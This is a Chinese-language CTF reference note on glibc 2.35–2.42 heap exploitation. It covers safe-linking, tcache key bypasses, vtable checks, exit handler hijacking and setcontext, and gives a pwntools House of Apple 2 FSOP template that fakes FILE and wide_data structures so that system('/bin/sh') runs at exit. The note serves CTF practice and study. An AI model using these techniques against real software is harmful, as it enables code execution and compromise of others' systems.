---
title: glibc 2.35–2.42 堆与 FSOP 适配
categories: ["pwn"]
topics:
  - glibc 2.35/2.39/2.41/2.42 版本差异
  - safe-linking 与 tcache key
  - vtable 校验与 _IO_wfile_jumps
  - _IO_list_all 与 _IO_flush_all_lockp
  - exit_funcs 与 tls_dtor_list
  - setcontext 偏移变化
  - House of Water/Apple 2/Emma/Botcake
signals:
  - 附件含 libc.so.6，题目指定 Ubuntu 22.04/24.04
  - 符号表无 __free_hook/__malloc_hook
  - "报错 unaligned tcache chunk detected 或 free(): invalid pointer"
  - 输出出现 tcache、_IO_wfile_underflow、stdout
  - checksec 显示 Full RELRO + PIE + NX，且 libc 为 2.35+
load_when: 拿到 2.35 以上 libc 的堆题，需要在无 hook 条件下构造泄露或 FSOP 提权时加载。
---

# glibc 2.35–2.42 堆与 FSOP 适配

> **适用版本**: glibc 2.35–2.42；重点覆盖 Ubuntu 22.04（2.35）、Ubuntu 24.04（2.39）、Fedora 42（2.41）与 2.42
> **最后更新**: 2026-11-29
> **覆盖**: hook 移除后的堆利用路线、safe-linking/tcache key、vtable 校验、`_IO_wfile_jumps`、`_IO_list_all`、exit_funcs/tls_dtor_list、setcontext 偏移、House of Water/Apple 2/Emma/Botcake 与版本差异
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 附件同时给出 `chall` 与 `libc.so.6`，或题目注明 “Ubuntu 22.04/24.04”；先读 libc 版本，不要套本机偏移。
- `readelf -s libc.so.6 | grep __free_hook` 为空：2.34 起 hook 已移除，不要再找 `__free_hook` 写 `system`。
- 堆菜单只有 add/delete/edit/show，delete 后仍可 edit/show：优先考虑 tcache poisoning、UAF 与 House of Water，而不是 hook。
- 报错含 `unaligned tcache chunk detected`、`free(): invalid pointer`、`malloc(): invalid size`：说明 safe-linking 或 tcache key 校验被触发。
- 程序调用 `exit`、`return` 或 `_IO_flush_all_lockp` 路径明显：FSOP 是 2.35+ 最稳的收尾方式之一。

### 5 分钟检查清单

```bash
file chall libc.so.6
checksec --file=chall
strings -a libc.so.6 | grep -E "GNU C Library|release version"
readelf -sW libc.so.6 | grep -E "__free_hook|__malloc_hook|_IO_wfile_jumps|_IO_list_all|setcontext|__exit_funcs"
readelf -S libc.so.6 | grep -E "__libc_IO_vtables|__libc_freeres"
python3 -c "from pwn import *; l=ELF('./libc.so.6'); print(l.version, hex(l.symbols['_IO_wfile_jumps']), hex(l.symbols['_IO_list_all']))"
```

```bash
# 有调试符号时看 setcontext 的真实偏移，而不是背 +53/+61
objdump -d -M intel libc.so.6 | grep -A40 '<setcontext@@' | head -n 60
```

### 现象与推断

| 现象 | 推断 | 下一步 |
|---|---|---|
| 无 `__free_hook`/`__malloc_hook` 符号 | libc ≥ 2.34 | 转 FSOP、exit_funcs、tcache metadata、`_IO_wfile_jumps` |
| tcache 链表 fd 看起来是随机值 | safe-linking 已启用（2.32+） | 用 `(pos>>12)^ptr` 解码/编码，泄露 heap 基址后再写 |
| double free 直接 abort 且提到 `key` | tcache key 校验（2.29+） | 改 `chunk+8` 的 key，或走 House of Water |
| 2.42 上 0x500 以上块也能进 tcache | `glibc.malloc.tcache_max` 被调大 | 读环境变量/题目说明，重算 bins |
| 伪造 vtable 指向堆即崩 | `_IO_vtable_check` 限制在 `__libc_IO_vtables` 段 | 用 `_IO_wfile_jumps` 等段内表，偏移仍在段内 |

## 核心知识点

### 1. 版本差异表（写 payload 前先确认）

| 版本 | hook | safe-linking | tcache | vtable 校验 | 备注 |
|---|---|---|---|---|---|
| 2.31 | 有 | 无 | 64 bins，默认 7/链 | 有 | 经典 `__free_hook` 时代 |
| 2.35 | 移除 | 有（2.32+） | 同 2.31 | 有 | Ubuntu 22.04 默认；`setcontext` 走 rdx |
| 2.39 | 移除 | 有 | 同 2.35 | 有 | Ubuntu 24.04 默认；最常见的新 libc |
| 2.41 | 移除 | 有 | 无大改 | 有 | 加入 AArch64 GCS（默认关），修复 `_IO_wfile_overflow` |
| 2.42 | 移除 | 有 | 可选大块缓存，上限 4 MiB | 有 | 2025-07-28 发布；大块需 tunable |

- hook 是编译期删除，`nm -D` 也找不到；2.42 大 tcache 需显式设 `glibc.malloc.tcache_max`，上限 4194304，默认仍按旧行为（需实测）。
- 2.41 的 AArch64 GCS 是 ARM 影子栈，不影响 x86-64 堆题，与 Intel CET 无关。

### 2. 从本机 libc 推导偏移

不要背“`_IO_wfile_jumps` 在 0x21b0”这类偏移，libc 构建、发行版补丁都会变。统一从附件 libc 取：

```python
from pwn import *
libc = ELF('./libc.so.6', checksec=False)
for s in ['_IO_2_1_stdout_', '_IO_2_1_stdin_', '_IO_list_all',
          '_IO_wfile_jumps', '_IO_file_jumps', 'setcontext',
          '__exit_funcs', 'system', 'environ']:
    print(s, hex(libc.symbols[s]))
```

- `_IO_wfile_jumps`、`_IO_file_jumps` 是数据符号（vtable），不是函数；`libc.symbols[...]` 得到表地址。
- `setcontext` 偏移反汇编确认：2.28 及以前指针在 `rdi`，约 `+53` 开始恢复；2.29+ 从 `rdx` 取，常见 `+61`。找 `mov rsp, [rdx+0xa0]` / `mov rcx, [rdx+0xa8]` / `push rcx` 的起始地址再减函数起点。
- libc 被 strip 时动态符号通常仍在；没有就用 build-id 匹配 libc 数据库。

### 3. safe-linking 与 tcache key

2.32+ 的 tcache/fastbin `fd` 写入前编码：

```text
encoded = (pos >> 12) ^ ptr
ptr     = encoded ^ (pos >> 12)
```

- `pos` 是存放 fd 的地址（`&chunk->next`），不是 user 指针；差一个字段就解错。
- tcache key 在 `chunk+8`（2.29+）：free 写入 `tcache` 指针；double free 时 `key == tcache` 会遍历链，命中即 abort。
- 绕过：UAF 清 key，或泄露 heap 后改 key；House of Water 直接把 tcache metadata 变成分配目标。
- `tcache_perthread_struct` 是 0x290 chunk：`counts[64]`（uint16）+ `entries[64]`，entries 不做 safe-linking，这是 Water 的入口。

### 4. vtable 校验、`_IO_wfile_jumps` 与 Apple 2

2.35+ 的 `_IO_vtable_check` 要求 FILE 的 `vtable` 落在 `__libc_IO_vtables` 段内；指向堆的伪造表会被拒绝。

- 段内可用表：`_IO_file_jumps`、`_IO_wfile_jumps`、`_IO_str_jumps` 等；用 `readelf -S` 查 `__libc_IO_vtables` 起止。
- `_IO_wfile_jumps` 的 `__overflow` 是 `_IO_wfile_overflow`；宽缓冲区未建立时走 `_IO_wdoallocbuf`，最终调 `fp->_wide_data->_wide_vtable->__doallocate(fp)`。
- 所以 Apple 2 的关键是伪造 `_wide_data`/`_wide_vtable`，把 `__doallocate` 写成 `system`，不是伪造 FILE vtable。

```text
fake FILE (heap)                      fake wide_data
+0x00  "/bin/sh\0"  (system 的参数)    +0x18 write_base = 0
+0x20  write_base = 0                 +0x20 write_ptr  = 1
+0x28  write_ptr  = 1                 +0xe0 _wide_vtable = fake_vtable
+0xa0  _wide_data = wide
+0xc0  _mode = 0
+0xd8  vtable = _IO_wfile_jumps
```

`_IO_flush_all_lockp` 的触发条件是：`_mode <= 0 && _IO_write_ptr > _IO_write_base`，或 `_mode > 0 && wide_data 的 write_ptr > write_base`；随后调用 `_IO_OVERFLOW`。把 `_IO_list_all` 指向 fake FILE 即可在 `exit`/`_IO_cleanup` 时触发。

### 5. exit_funcs、tls_dtor_list 与 setcontext

`__run_exit_handlers` 遍历 `__exit_funcs`，按 `flavor` 调用：

```c
struct exit_function {
    long flavor;                 // ef_free=0, ef_on=1, ef_cxa=2
    union {
        void (*at)(void);
        struct { void (*fn)(int, void *); void *arg; } on;
        struct { void (*fn)(void *, int); void *arg; void *dso_handle; } cxa;
    } func;
};
```

- 函数指针调用前做 `PTR_DEMANGLE`：x86-64 先 `ror 0x11` 再异或 `fs:0x30`；伪造反向 `xor fs:0x30` 后 `rol 0x11`。需泄露 guard 或只改已有项 `arg/flavor`。
- `tls_dtor_list` 由 `__call_tls_dtors` 遍历，节点含 `func/obj/map/next`，`func` 同样 demangle；适合不碰 `_IO_list_all` 的任意写（需实测）。
- `setcontext`：≤2.28 用 `+53`、指针在 `rdi`；2.29+ 用 `+61`、从 `rdx` 读，后者需 `mov rdx,[rdi+8]` 类 gadget。
- fake ucontext：`rsp 0xa0`、`rip 0xa8`、`rdi 0x68`、`rsi 0x70`、`rdx 0x88`、`rcx 0xa8`、`rbx 0x80`、`rbp 0x78`、`r12 0x48`、`r13 0x50`；`rip/rcx` 共用 0xa8。

### 6. House 速查（2.35+ 可用性）

| House | 前提 | 结果 | 2.35+ 注意 |
|---|---|---|---|
| Botcake | tcache 满 + double free，7+2 布置 | 重叠 chunk / 改 tcache 链 | 需先填满 tcache，再 free 到 unsorted |
| Water | UAF/double free/overflow，能改 tcache metadata | 分配回 `tcache_perthread_struct` | 依赖 counts/entries 布局；原版需 4-bit 暴力，2.41 小 bin 变体可省 |
| Apple 2 | 任意写 `_IO_list_all` + 堆布置 | `exit` 时 `system("/bin/sh")` | 必须用段内 vtable；`_wide_vtable` 伪造 |
| Emma | 任意写 `_IO_list_all` + `_IO_str_jumps` | `_IO_str_overflow` 调 `malloc`/`free` 回调 | 依赖 `_IO_str_jumps` 槽与函数指针，需实测 |

## 攻击链与解题流程

### Step 1：锁定 libc 与可利用面

```bash
python3 -c "from pwn import *; l=ELF('./libc.so.6'); print(l.version)"
readelf -sW libc.so.6 | grep -E "_IO_wfile_jumps|_IO_list_all|setcontext"
```

前提：能拿到题目 libc；失败分支：只给 `libc.so.6` 的部分符号时，用 build-id 在 libc database 匹配，不要拿本机 libc 硬套。

### Step 2：先要 leak，再谈写

- 堆题优先 `show` 泄露 heap，或 stdout 的 `_IO_write_base` 低字节清零制造大 leak。
- 无 show 时用 unsorted bin 的 `fd/bk` 指回 `main_arena`，或 tcache metadata 里的 heap 指针。
- 失败分支：泄露值末 12 位不对，通常是拿到了错的 chunk 或没减 chunk 头；用 gdb `vis`/`hexdump` 对照。

### Step 3：把 UAF 变成任意写

```python
# 以 tcache poisoning 为例；pos 为 chunk 地址，target 为想要写的位置
encoded = (pos >> 12) ^ target
edit(idx, p64(encoded))
```

前提：能编辑已 free 的 chunk，且知道 heap 基址；失败分支：`unaligned tcache chunk detected` 表示 target 未按 0x10 对齐，或 `pos` 取错。

### Step 4：Apple 2 收尾（完整堆 + FSOP 示例）

```python
from pwn import *
context.binary = elf = ELF('./chall')
libc = ELF('./libc.so.6')
p = process('./chall')

fake = bytearray(0x100)
fake[0x00:0x08] = b'/bin/sh\0'          # system 的参数就是 fake FILE 本身
fake[0x20:0x28] = p64(0)                # _IO_write_base
fake[0x28:0x30] = p64(1)                # _IO_write_ptr > base
fake[0xa0:0xa8] = p64(wide_addr)        # _wide_data
fake[0xc0:0xc4] = p32(0)                # _mode = 0
fake[0xd8:0xe0] = p64(libc.symbols['_IO_wfile_jumps'])

wide = bytearray(0x100)
wide[0x18:0x20] = p64(0)                # wide write_base
wide[0x20:0x28] = p64(1)                # wide write_ptr
wide[0xe0:0xe8] = p64(vtable_addr)      # _wide_vtable

vt = bytearray(0x100)
vt[0x60:0x68] = p64(libc.symbols['system'])  # __doallocate
# 依次把 fake/wide/vt 写到已知堆地址，再把 _IO_list_all 改成 fake_addr
# 触发 exit 或让 main return
```

前提：任意写且 `_IO_list_all` 可写；不进 flush 多是没触发 `exit`，或 `_chain` 非 0；改道 `__exit_funcs`/`tls_dtor_list`。

## 常见变体与绕过

- **无 leak**：partial overwrite tcache fd 的低 12 位，把目标改到 stdout/`_IO_2_1_stdout_`；成功率靠页内偏移，失败就重开。
- **无 FSOP 触发点**：改 `__exit_funcs` 的 `flavor/arg`，或 `tls_dtor_list`；需要 pointer guard 时先泄露 `fs:0x30`。
- **seccomp 只允许 ORW**：Apple 2 的 `system` 会被拦，改 `setcontext` 做 ORW ROP，或 `mprotect` 后跳 shellcode。
- **2.39/Ubuntu 24.04**：发行版补丁改变偏移，必须用附件 libc 并重算 vtable 段边界。

## 工具与脚本模板

### libc 偏移与环境检查

```python
from pwn import *
libc = ELF('./libc.so.6', checksec=False)
print('version:', libc.version)
print('stdout:', hex(libc.symbols['_IO_2_1_stdout_']))
print('list_all:', hex(libc.symbols['_IO_list_all']))
print('wfile_jumps:', hex(libc.symbols['_IO_wfile_jumps']))
print('system:', hex(libc.symbols['system']))
```

### gdb 断点

```gdb
set pagination off
b _IO_flush_all_lockp
b _IO_wfile_overflow
b _IO_wdoallocbuf
b *(&system)
run
```

### how2heap 对照

```bash
git clone --depth 1 https://github.com/shellphish/how2heap
cd how2heap && make glibc_2.41/house_of_water
./glibc_2.41/house_of_water
```

说明：先 `ldd --version` 对齐版本目录；不一致就换目录或 Docker 镜像（需实测）。

## 易错点与验证

| 易错点 | 现象 | 如何确认假设 |
|---|---|---|
| 用本机 libc 偏移 | 本地通、远程崩 | `libc.version` 与题目发行版一致；所有偏移从附件取 |
| 把 `_IO_wfile_jumps` 当函数 | 跳到数据段执行 | `readelf -s` 看类型是 OBJECT；vtable 应写入 FILE 的 `+0xd8` |
| vtable 指向堆 | `_IO_vtable_check` abort | 检查指针落在 `__libc_IO_vtables` 段内 |
| `setcontext+53` 用在 2.29+ | 寄存器全错 | 反汇编确认是 `rdi` 还是 `rdx` 版本 |
| 忘记 safe-linking 对齐 | `unaligned tcache chunk detected` | target 必须 0x10 对齐；`pos` 用 `&chunk->next` |
| Apple 2 参数不是 `/bin/sh` | `system` 收到乱码 | fake FILE 首 8 字节写 `/bin/sh\0`，或换 one_gadget |
| 没有触发 flush | 断点不进 `_IO_flush_all_lockp` | 让程序走 `exit`/`return`；或手动调用 `_IO_cleanup` |

## 进阶方向

- 研究 2.42 的 tcache 大块路径：`tcache_max` 改变后，哪些尺寸不再进 unsorted，直接影响 largebin attack 的可行性。
- 关注 `_IO_wfile_underflow_mmap`、`_IO_str_overflow` 等替代 vtable 槽，构造不依赖 `_IO_wfile_jumps` 的链。
- 在 AArch64 上叠加 PAC/GCS：`setcontext` 恢复地址会被 PAC 校验，需换 JOP/COP 思路（见 `knowledge/pwn-cet-jop-cop.md`）。
- 把 exit_funcs 与 `tls_dtor_list` 做成不依赖 `_IO_list_all` 的备用收尾，降低“flush 不触发”的风险。

## 参考来源

- [glibc 2.42 发布公告](https://sourceware.org/pipermail/libc-announce/2025/000048.html) — 访问于 2026-11-29
- [glibc 2.41 发布公告](https://sourceware.org/pipermail/libc-announce/2025/000045.html) — 访问于 2026-11-29
- [House of Water: leakless heap exploitation](https://corgi.rip/posts/leakless_heap_1/) — 访问于 2026-11-29
- [how2heap glibc_2.41 house_of_water.c](https://raw.githubusercontent.com/shellphish/how2heap/master/glibc_2.41/house_of_water.c) — 访问于 2026-11-29
- [Exit handlers and pointer mangling](https://blog.davidherm.es/posts/exit_funcs) — 访问于 2026-11-29
- [setcontext register control](https://algoatson.github.io/p/setcontext-register-control/) — 访问于 2026-11-29
